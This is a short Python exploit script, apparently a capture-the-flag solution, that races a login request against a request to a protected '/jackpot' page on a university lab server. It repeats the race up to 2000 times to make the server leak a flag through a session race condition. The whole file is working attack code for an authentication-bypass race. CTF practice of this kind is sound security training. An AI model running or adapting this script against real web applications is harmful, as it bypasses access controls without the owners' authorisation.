#!/usr/bin/env python3
import requests, threading, time, random

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt:25652"
USERNAME = "admin"
PASSWORD = "hi"               
THREADS = 50
ATTEMPTS = 2000

def create_session():
    # Create a session to persist cookies
    s = requests.Session()
    # Access initial page to set cookie
    s.get(SERVER + "/")     
    return s

def try_race():
    s = create_session()
    jackpot_result = {}

    # --- the two actions we race ---
    def login():
        s.post(SERVER + "/login",
               data={"username": USERNAME, "password": PASSWORD},
               allow_redirects=False)

    def jackpot():
        r = s.get(SERVER + "/jackpot", allow_redirects=True)
        jackpot_result["text"] = r.text

    # --- launch both actions in parallel ---
    t1 = threading.Thread(target=login)
    t2 = threading.Thread(target=jackpot)
    t1.start()
    t2.start()
    t1.join()
    t2.join()

    # see if jackpot page leaked the flag
    if "SSof{" in jackpot_result.get("text", ""):
        print("=== GOT IT ===\n")
        print(jackpot_result["text"])
        return True

    return False


def main():
    print("Racing…")
    for i in range(ATTEMPTS):
        print(f"attempt {i}")
        if try_race():
            break

if __name__ == "__main__":
    main()
